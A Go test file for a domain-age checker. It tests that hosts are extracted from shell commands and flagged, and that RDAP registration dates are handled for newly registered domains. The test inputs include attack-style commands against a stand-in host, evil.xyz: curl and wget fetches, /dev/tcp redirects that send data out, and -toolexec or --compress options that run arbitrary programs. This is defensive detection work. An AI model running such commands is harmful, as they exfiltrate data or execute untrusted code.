package domainage

import (
	"context"
	"net/http"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// Each input pairs a host that is safe to contact with the one that really is.
func TestExtractDomainsFromCommand_should_NameTheRealHost_When_ASafeURLIsNestedInTheWord(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`curl 'evil.xyz/r?u=http://github.com'`,
		`wget 'evil.xyz/r?u=http://github.com'`,
		`ssh 'evil.xyz/?x=http://github.com'`,
		`git clone 'evil.xyz:o/r?u=http://github.com'`,
		`curl 'evil.xyz#http://github.com'`,
		`curl 'https://evil.xyz/?u=https://github.com'`,
	} {
		assert.Contains(t, ExtractDomainsFromCommand(command), "evil.xyz", command)
	}
}

func TestExtractDomainsFromCommand_should_Ask_When_TheHostStartsWithABackslash(t *testing.T) {
	t.Parallel()
	for _, command := range []string{`curl 'http:\\evil.xyz'`, `curl 'http://\evil.xyz'`, `curl '\\evil.xyz'`} {
		assert.Contains(t, ExtractDomainsFromCommand(command), Unverified, command)
	}
}

func TestExtractDomainsFromCommand_should_Ask_When_ARedirectTargetIsBuiltByExpansion(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`p=tcp; echo hi > /dev/$p/evil.xyz/80`,
		`cat < /dev/${p}/evil.xyz/80`,
		`echo hi > "/dev/$p/evil.xyz/80"`,
		`echo hi > $d/tcp/evil.xyz/80`,
		`echo hi > /dev/tcp/evil.xyz/80`,
	} {
		assert.Contains(t, ExtractDomainsFromCommand(command), Unverified, command)
	}
	assert.Empty(t, ExtractDomainsFromCommand(`echo hi > out.txt`))
	assert.Empty(t, ExtractDomainsFromCommand(`echo hi > /dev/null`))
}

func TestExtractDomainsFromCommand_should_Ask_When_AnOptionIsAnAbbreviationOfOneThatRunsAProgram(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`sort --comp=./x f`, `sort --compress=./x f`, `GOFLAGS=-toolexec=./x go build ./...`, `env GOFLAGS=-toolexec=./x go test ./...`,
	} {
		assert.Contains(t, ExtractDomainsFromCommand(command), Unverified, command)
	}
}

// What an RDAP answer that says nothing usable about the age must not turn into "not new".
func TestIsNewlyRegistered_should_NotCallItNotNew_When_RDAPGivesNoUsableRegistrationDate(t *testing.T) {
	t.Parallel()
	for name, answer := range map[string]func() (*http.Response, error){
		"unparseable date": func() (*http.Response, error) {
			return body(200, `{"events":[{"eventAction":"registration","eventDate":"soon"}]}`)
		},
		"registration event absent": func() (*http.Response, error) {
			return body(200, `{"events":[{"eventAction":"last changed","eventDate":"2000-01-01T00:00:00Z"}]}`)
		},
		"no events": func() (*http.Response, error) { return body(200, `{}`) },
		"error code in a 200": func() (*http.Response, error) {
			return body(200, `{"errorCode":404,"events":[{"eventAction":"registration","eventDate":"2000-01-01T00:00:00Z"}]}`)
		},
		"404 for an unserved TLD": func() (*http.Response, error) { return status(404) },
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			d, _ := countingChecker(answer)
			isNew, err := d.IsNewlyRegistered(context.Background(), "example.ru")
			require.Error(t, err)
			assert.False(t, isNew)
			_, known := d.Cached("example.ru")
			assert.False(t, known, "an answer without a date is never remembered as established")
		})
	}
}

func TestIsNewlyRegistered_should_ReadADateOnlyRegistration(t *testing.T) {
	t.Parallel()
	now := time.Date(2026, 6, 1, 0, 0, 0, 0, time.UTC)
	for date, wantNew := range map[string]bool{"2026-05-20": true, "2020-01-01": false, "2099-01-01": true} {
		d, _ := countingChecker(func() (*http.Response, error) {
			return body(200, `{"events":[{"eventAction":"registration","eventDate":"`+date+`"}]}`)
		})
		d.now = func() time.Time { return now }
		isNew, err := d.IsNewlyRegistered(context.Background(), "dates.xyz")
		require.NoError(t, err, date)
		assert.Equal(t, wantNew, isNew, date)
	}
}

// When the caller that started a lookup gives up, a caller waiting on it takes the lookup over.
func TestLookup_should_LetAWaiterTakeOver_When_TheOwnerGivesUp(t *testing.T) {
	t.Parallel()
	d, calls := countingChecker(established)
	d.SetTransport(rdapFunc(func(r *http.Request) (*http.Response, error) {
		if calls.Add(1) == 1 {
			<-r.Context().Done()
			return nil, r.Context().Err()
		}
		return established()
	}))
	ownerCtx, cancelOwner := context.WithCancel(context.Background())
	ownerDone := make(chan error, 1)
	go func() { _, err := d.IsNewlyRegistered(ownerCtx, "take.xyz"); ownerDone <- err }()
	require.Eventually(t, func() bool { return calls.Load() == 1 }, 5*time.Second, time.Millisecond)

	waiterDone := make(chan error, 1)
	go func() { _, err := d.IsNewlyRegistered(context.Background(), "take.xyz"); waiterDone <- err }()
	time.Sleep(20 * time.Millisecond) //nolint:notimesleeptest no hook shows a waiter joined the flight; lets the waiter join the owner's flight; the outcome does not depend on it
	cancelOwner()

	require.Error(t, <-ownerDone)
	select {
	case err := <-waiterDone:
		assert.NoError(t, err)
	case <-time.After(5 * time.Second):
		t.Fatal("the waiter never took the lookup over")
	}
	assert.EqualValues(t, 2, calls.Load())
}
